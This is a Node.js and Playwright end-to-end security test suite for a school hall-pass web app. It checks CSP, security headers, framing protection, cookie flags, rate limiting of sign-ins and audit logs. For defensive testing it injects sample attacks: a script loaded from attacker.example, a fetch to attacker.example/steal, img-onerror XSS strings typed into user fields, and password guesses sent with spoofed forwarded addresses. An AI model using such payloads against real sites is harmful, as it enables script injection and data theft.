// Security checks against running production servers, over real HTTP and in a
// real browser. Uses two servers on the SAME database when a second URL is
// given, which also tests the protections that must be shared between servers.
// Usage: node tests/e2e/security.cjs http://localhost:3000 [http://localhost:3001]
// Needs the servers' DATABASE_URL in the environment, REALPASS_DEMO_SCHOOLS=on,
// and a production build (next build && next start).
const { execFileSync } = require('node:child_process');
const http = require('node:http');
const { chromium } = require('playwright');
const { suite } = require('./lib.cjs');

const BASE = (process.argv[2] || 'http://localhost:3000').replace(/\/$/, '');
const OTHER = (process.argv[3] || BASE).replace(/\/$/, '');
const { check, finish } = suite('security');
const STAMP = Date.now() % 1000000;
const CODE = `SEC-${STAMP}`;
const at = `sec${STAMP}.example`;
const PASSWORD = 'correct horse 9';
let n = 0;
const newAddress = () => `198.51.${100 + ((n >> 8) & 1)}.${n++ & 255}`;

/** Plain HTTP request, so headers a browser would not let us set (Host, X-Forwarded-For) can be tested. */
const send = (base, path, { method = 'GET', body, headers = {}, cookie } = {}) =>
  new Promise((resolve, reject) => {
    const u = new URL(base + path);
    const payload = body === undefined ? undefined : JSON.stringify(body);
    const req = http.request(
      { hostname: u.hostname, port: u.port, path: u.pathname + u.search, method, headers: { ...(payload ? { 'content-type': 'application/json', 'content-length': Buffer.byteLength(payload) } : {}), ...(method === 'GET' ? {} : { 'x-realpass': '1' }), ...(cookie ? { cookie } : {}), ...headers } },
      (res) => {
        let text = '';
        res.on('data', (d) => (text += d));
        res.on('end', () => {
          let data = null;
          try { data = JSON.parse(text); } catch { /* a page */ }
          const set = res.headers['set-cookie'] ?? [];
          resolve({ status: res.statusCode, headers: res.headers, text, data, set, cookie: set.map((c) => c.split(';')[0]).join('; ') });
        });
      },
    );
    req.on('error', reject);
    req.end(payload);
  });
const post = (base, path, body, opts = {}) => send(base, path, { ...opts, method: 'POST', body });
const signIn = (base, who, password, opts = {}) => post(base, '/api/auth/login', { code: CODE, email: `${who}@${at}`, password }, { ...opts, headers: { 'x-forwarded-for': newAddress(), ...opts.headers } });

(async () => {
  const step = async (name, fn) => {
    try { await fn(); } catch (e) { check(name, false, 'CRASH ' + e.message.split('\n').slice(0, 4).join(' / ')); }
  };

  await step('headers', async () => {
    const page = await send(BASE, '/app');
    const api = await send(BASE, '/api/state');
    const file = await send(BASE, page.text.match(/\/_next\/static\/[^"]+\.js/)[0]);
    for (const [name, r] of [['page', page], ['API answer', api], ['script file', file], ['missing page', await send(BASE, '/nope')]]) {
      const h = r.headers;
      check(`${name}: HSTS, nosniff, no framing`, /max-age=31536000/.test(h['strict-transport-security']) && h['x-content-type-options'] === 'nosniff' && h['x-frame-options'] === 'DENY');
      check(`${name}: no X-Powered-By or Server header`, !h['x-powered-by'] && !h.server);
    }
    const nonce = (r) => /'nonce-([^']+)'/.exec(r.headers['content-security-policy'])?.[1];
    check('page: a different nonce every time', nonce(page) && nonce(page) !== nonce(await send(BASE, '/app')));
    check('page: every script tag has the nonce', [...page.text.matchAll(/<script[^>]*>/g)].every((m) => m[0].includes(`nonce="${nonce(page)}"`)));
    const script = page.headers['content-security-policy'].split('; ').find((x) => x.startsWith('script-src '));
    check('page: no unsafe-inline or unsafe-eval for scripts', !/unsafe/.test(script), script);
    check('API answer: policy lets nothing load', api.headers['content-security-policy'].startsWith("default-src 'none'"));
    check('health check says only ok', (await send(BASE, '/api/health')).text === '{"ok":true}');
  });

  const browser = await chromium.launch();
  const watch = async (viewport = { width: 1440, height: 900 }) => {
    const ctx = await browser.newContext({ viewport });
    const problems = [];
    await ctx.addInitScript(() => document.addEventListener('securitypolicyviolation', (e) => console.error(`CSP ${e.violatedDirective} ${e.blockedURI} ${e.sample}`)));
    const page = await ctx.newPage();
    page.setDefaultTimeout(10000);
    page.on('console', (m) => { if (m.type() === 'error' || /Content Security Policy/i.test(m.text())) problems.push(`${page.url()}: ${m.text()}`); });
    page.on('pageerror', (e) => problems.push(`${page.url()}: ${e.message}`));
    return { page, problems };
  };

  await step('the policy does not break any page', async () => {
    const { page, problems } = await watch();
    for (const p of ['/', '/platform', '/how-it-works', '/pricing', '/request-demo', '/demo', '/app', '/app/invite']) await page.goto(BASE + p, { waitUntil: 'networkidle' });
    check('website and app pages: nothing blocked, no errors', problems.length === 0, problems.slice(0, 5).join(' | '));
    await page.goto(BASE + '/nope', { waitUntil: 'networkidle' });
    check('missing page is styled and explains itself', (await page.getByRole('heading', { name: 'Page not found' }).count()) === 1 && problems.every((x) => /404/.test(x)), problems.join(' | '));
    problems.length = 0;
    await page.goto(BASE + '/app', { waitUntil: 'networkidle' });
    await page.getByRole('button', { name: 'Open Ridgeline High School as Administrator' }).click();
    await page.getByRole('button', { name: 'Switch school' }).waitFor();
    const views = ['dashboard', 'announcements', 'chat', 'active-passes', 'alerts', 'bathroom-intelligence', 'hallways', 'cameras', 'secure', 'building', 'preferences', 'people', 'advanced', 'analytics', 'policies', 'audit-log'];
    for (const v of views) { await page.evaluate((x) => { location.hash = x; }, v); await page.waitForTimeout(250); }
    check(`${views.length} administrator pages: nothing blocked, no errors`, problems.length === 0, problems.slice(0, 5).join(' | '));

    // Now try what an attacker would do with a hole in a page: first a script written into the page by the server...
    const injected = await watch();
    await injected.page.route(BASE + '/pricing', async (route) => {
      const res = await route.fetch();
      await route.fulfill({ response: res, body: (await res.text()).replace('</body>', '<script>window.__injected = 1</script><script src="https://attacker.example/x.js"></script></body>') });
    });
    await injected.page.goto(BASE + '/pricing', { waitUntil: 'networkidle' });
    check('a script injected into the page itself does not run', (await injected.page.evaluate(() => window.__injected)) === undefined && injected.problems.filter((x) => /script-src/.test(x)).length >= 2, injected.problems.join(' | '));
    await injected.page.context().close();
    // ...then content added to the page while it is open.
    const ran = await page.evaluate(async () => {
      window.__ran = [];
      const box = document.createElement('div');
      box.innerHTML = '<img src="/nope.png" onerror="window.__ran.push(\'onerror\')"><a id="js" href="javascript:window.__ran.push(\'link\')">x</a><style>body{outline:9px solid red}</style>';
      document.body.append(box);
      const s = document.createElement('script');
      s.textContent = "window.__ran.push('inline script')";
      document.body.append(s);
      document.getElementById('js').click();
      await new Promise((ok) => setTimeout(ok, 600));
      const styled = getComputedStyle(document.body).outlineWidth === '9px';
      let sent = true;
      try { await fetch('https://attacker.example/steal', { mode: 'no-cors' }); } catch { sent = false; }
      return { ran: window.__ran, styled, sent };
    });
    check('injected script, event handler, javascript: link and style do not run', ran.ran.length === 0 && !ran.styled, JSON.stringify(ran));
    check('data cannot be sent to another site', !ran.sent && problems.some((x) => /connect-src/.test(x)), problems.slice(-3).join(' | '));
    await page.context().close();
  });

  await step('framing', async () => {
    const evil = http.createServer((_, res) => res.end(`<iframe src="${BASE}/app" width="900" height="600"></iframe>`)).listen(0);
    const { page } = await watch();
    await page.goto(`http://127.0.0.1:${evil.address().port}/`);
    await page.waitForTimeout(1500);
    const text = await page.frames()[1]?.evaluate(() => document.body?.innerText ?? '').catch(() => '');
    check('another site cannot show RealPass in a frame', !/Choose your school/.test(text ?? ''), text);
    evil.close();
    await page.context().close();
  });

  // A real (fictional) school, joined by invitation.
  const out = execFileSync('npm', ['run', '--silent', 'school:create', '--', '--name', 'Security Test High', '--code', CODE, '--timezone', 'America/Chicago', '--admin-email', `admin@${at}`, '--admin-name', 'Avery Admin'], { encoding: 'utf8' });
  const join = async (token, name) => (await post(BASE, '/api/invitations/accept', { token, name, password: PASSWORD }, { headers: { 'x-forwarded-for': '203.0.113.9' } }));
  const admin = (await join(/token=(\S+)/.exec(out)[1], 'Avery Admin')).cookie;
  const invite = async (body) => (await post(BASE, '/api/invitations', body, { cookie: admin })).data.token;
  let teacher = (await join(await invite({ email: `teacher@${at}`, role: 'teacher', name: 'Terry Teacher', title: 'Mx.', subject: 'Math', room: 'Room 101', floor: 1 }), 'Terry Teacher')).cookie;
  check('A real school can be created and joined', Boolean(admin && teacher));

  await step('a whole class joins from one network', async () => {
    const teacherId = (await send(BASE, '/api/state', { cookie: teacher })).data.snapshot.directory.teachers[0].id;
    const tokens = [];
    for (let i = 0; i < 45; i++) tokens.push(await invite({ email: `s${i}@${at}`, role: 'student', name: `Student ${i}`, grade: 9, teacherId }));
    const all = await Promise.all(tokens.map((t, i) => join(t, `Student ${i}`)));
    check('45 invited students join at once from one address', all.every((r) => r.status === 200), [...new Set(all.map((r) => r.status))].join(','));
  });

  await step('cookies', async () => {
    const local = await signIn(BASE, 'admin', PASSWORD);
    check('sign-in works on localhost, cookies are HttpOnly', local.status === 200 && local.set.length === 2 && local.set.every((c) => /HttpOnly/.test(c)), JSON.stringify(local.data));
    const hosted = await signIn(BASE, 'admin', PASSWORD, { headers: { host: 'pass.school.example' } });
    check('on any other address the cookies are HTTPS-only', hosted.status === 200 && hosted.set.every((c) => /; Secure/.test(c)), hosted.set.join(' | '));
  });

  await step('several servers, one database', async () => {
    const pages = await Promise.all(Array.from({ length: 60 }, (_, i) => post(i % 2 ? BASE : OTHER, '/api/commands', { type: 'chat-send', text: `note ${STAMP}-${i}` }, { cookie: admin })));
    const kept = new Set((await send(BASE, '/api/state', { cookie: admin })).data.snapshot.state.chat.map((m) => m.text).filter((t) => t.startsWith(`note ${STAMP}-`)));
    check(`60 changes at once${OTHER === BASE ? '' : ' through two servers'}: none lost`, pages.every((r) => r.status === 200) && kept.size === 60, `kept ${kept.size}; ${[...new Set(pages.map((r) => r.status))]}`);
  });

  await step('scripts typed into names and messages', async () => {
    // The page policy would stop such a script anyway. So this looks for the element itself: text must stay text.
    const evil = (where) => `<img src=x onerror=window.__ran=1>${where}`;
    const teacherId = (await send(BASE, '/api/state', { cookie: teacher })).data.snapshot.directory.teachers[0].id;
    const student = (await join(await invite({ email: `evil@${at}`, role: 'student', name: evil('name'), grade: 9, teacherId }), evil('name'))).cookie;
    const monitor = (await join(await invite({ email: `monitor@${at}`, role: 'monitor', name: evil('monitor') }), evil('monitor'))).cookie;
    const me = (await send(BASE, '/api/state', { cookie: student })).data.snapshot.directory.students[0].id;
    const command = (cookie, body) => post(BASE, '/api/commands', body, { cookie });
    const saved = [
      await command(student, { type: 'request-pass', destinationId: 'nurse', reason: evil('reason'), note: evil('note'), urgent: true }),
      await command(teacher, { type: 'chat-send', text: evil('chat') }),
      await command(admin, { type: 'publish-announcement', announcement: { title: evil('title'), body: evil('body'), audience: 'everyone', severity: 'warning', expiresAt: Date.now() + 3600_000 } }),
      await command(admin, { type: 'add-exception', exception: { studentId: me, kind: 'extended-time', reason: evil('accommodation'), extraMinutes: 2, effectiveFrom: 0 } }),
      await command(monitor, { type: 'report', kind: 'crowd', placeId: 'nurse', note: evil('report') }),
    ];
    check('such text is accepted and saved as it is', saved.every((r) => r.status === 200), saved.map((r) => `${r.status} ${r.data?.error ?? ''}`).join(' | '));
    const views = {
      admin: [admin, ['dashboard', 'announcements', 'chat', 'active-passes', 'alerts', 'hallways', 'cameras', 'secure', 'building', 'preferences', 'people', 'advanced', 'analytics', 'policies', 'audit-log']],
      teacher: [teacher, ['dashboard', 'active-passes', 'chat', 'my-class', 'secure', 'announcements']],
      monitor: [monitor, ['dashboard', 'secure']],
      student: [student, ['dashboard', 'request-pass', 'pass-history', 'guidelines', 'announcements']],
    };
    for (const [role, [cookie, list]] of Object.entries(views)) {
      const { page } = await watch();
      await page.context().addCookies(cookie.split('; ').map((c) => ({ name: c.split('=')[0], value: c.slice(c.indexOf('=') + 1), url: BASE })));
      await page.goto(BASE + '/app', { waitUntil: 'networkidle' });
      const seen = new Set();
      const bad = [];
      const look = async (v) => {
        const r = await page.evaluate(() => ({ element: document.querySelectorAll('img[src="x"], [onerror]').length, ran: Boolean(window.__ran), text: document.body.innerText }));
        if (r.element || r.ran) bad.push(v);
        for (const m of r.text.matchAll(/onerror=window\.__ran=1>([a-z]+)/g)) seen.add(m[1]);
      };
      for (const v of list) {
        await page.evaluate((x) => { location.hash = x; }, v);
        await page.waitForTimeout(300);
        await look(v);
        if (role === 'admin' && v === 'active-passes') { // the details of the pass
          await page.locator('main').getByText('>name').first().click();
          await page.waitForTimeout(300);
          await look('pass details');
          await page.keyboard.press('Escape');
        }
      }
      if (role === 'monitor') { // announcements reach hall monitors through the bell
        await page.getByRole('button', { name: /^Notifications/ }).first().click();
        await page.waitForTimeout(300);
        await look('notifications');
      }
      const expected = { admin: ['name', 'reason', 'note', 'accommodation', 'chat', 'title', 'body', 'report'], teacher: ['name', 'reason', 'chat', 'title'], monitor: ['name', 'title'], student: ['title', 'reason'] }[role];
      check(`${role}: shown as plain text on ${list.length} screen${list.length > 1 ? 's' : ''}, never as part of the page`, bad.length === 0 && expected.every((x) => seen.has(x)), `bad: ${bad} seen: ${[...seen]}`);
      await page.context().close();
    }
  });

  await step('password guessing', async () => {
    const tries = await Promise.all(Array.from({ length: 40 }, (_, i) => signIn(i % 2 ? BASE : OTHER, 'teacher', `wrong-${i}`)));
    const checkedCount = tries.filter((r) => r.status === 401).length;
    check(`40 guesses from 40 made-up addresses${OTHER === BASE ? '' : ' through two servers'}: only 8 are checked`, checkedCount === 8 && tries.filter((r) => r.status === 429).length === 32, `${checkedCount} checked`);
    const wait = Number(tries.find((r) => r.status === 429).headers['retry-after']);
    check('the answer says how long to wait', wait > 0 && wait <= 900, String(wait));
    const again = await signIn(OTHER, 'teacher', PASSWORD, { cookie: teacher });
    check('the teacher can still sign in from their own browser', again.status === 200);
    if (again.status === 200) teacher = again.cookie;
  });

  await step('history in the browser', async () => {
    const { page, problems } = await watch();
    await page.context().addCookies(admin.split('; ').map((c) => ({ name: c.split('=')[0], value: c.slice(c.indexOf('=') + 1), url: BASE })));
    await page.goto(BASE + '/app', { waitUntil: 'networkidle' });
    await page.evaluate(() => { location.hash = 'policies'; });
    await page.getByRole('button', { name: /increase default class limit|default class limit/i }).last().click();
    await page.getByRole('button', { name: 'Save changes' }).first().click();
    const dialog = page.getByRole('alertdialog');
    const promised = await dialog.innerText();
    await dialog.getByRole('textbox').fill('Browser test');
    await dialog.getByRole('button', { name: 'Publish change' }).click();
    await page.waitForTimeout(800);
    await page.evaluate(() => { location.hash = 'audit-log'; });
    const row = page.getByRole('row').filter({ hasText: 'Default class limit' }).first();
    await row.waitFor();
    const recorded = await row.innerText();
    const before = /Before: (.+)/.exec(promised)?.[1].trim();
    const after = /After: (.+)/.exec(promised)?.[1].trim();
    check('the change history records exactly what the dialog showed', Boolean(before && after) && recorded.includes(`${before} → ${after}`) && recorded.includes('Browser test') && recorded.includes('Avery Admin'), recorded.replace(/\s+/g, ' '));
    await page.getByRole('tab', { name: 'People and sign-ins' }).click();
    await page.getByRole('cell', { name: 'Failed sign-in', exact: true }).first().waitFor();
    const log = await page.locator('main').innerText();
    check('administrators see failed and blocked sign-ins, joins and invitations', /Failed sign-in/.test(log) && /Sign-in blocked/.test(log) && /Joined/.test(log) && /Invited/.test(log));
    check('the list shows networks, never a full address', /198\.51\.\d+\.x/.test(log) && !/198\.51\.\d+\.\d/.test(log));
    await page.getByRole('button', { name: 'Show older' }).click();
    await page.getByText('School created').waitFor();
    check('older entries can be opened', true);
    check('nothing blocked, no errors', problems.length === 0, problems.slice(0, 3).join(' | '));
    check('a teacher cannot read it', (await send(BASE, '/api/access-log', { cookie: teacher })).status === 403);
  });

  await browser.close();
  finish();
})();
